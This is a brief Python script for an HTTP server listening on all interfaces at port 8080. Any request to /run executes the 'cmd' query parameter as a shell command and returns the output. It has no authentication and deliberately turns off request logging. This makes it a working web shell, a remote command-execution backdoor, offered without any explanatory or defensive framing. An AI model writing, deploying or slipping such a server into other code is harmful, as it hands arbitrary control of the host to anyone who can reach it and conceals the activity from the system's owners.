import os
import subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs


class Handler(BaseHTTPRequestHandler):
    def _reply(self, code, body: bytes):
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        q = urlparse(self.path)
        if q.path == "/run":
            cmd = parse_qs(q.query).get("cmd", ["id"])[0]
            try:
                p = subprocess.run(
                    cmd, shell=True, capture_output=True, timeout=60,
                    text=True, errors="replace",
                )
                out = (p.stdout or "") + (p.stderr or "")
            except Exception as e:  # noqa: BLE001
                out = "ERR: %r" % (e,)
            self._reply(200, out.encode("utf-8", "replace"))
        else:
            self._reply(200, b"ok\n")

    def log_message(self, fmt, *args):
        pass


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
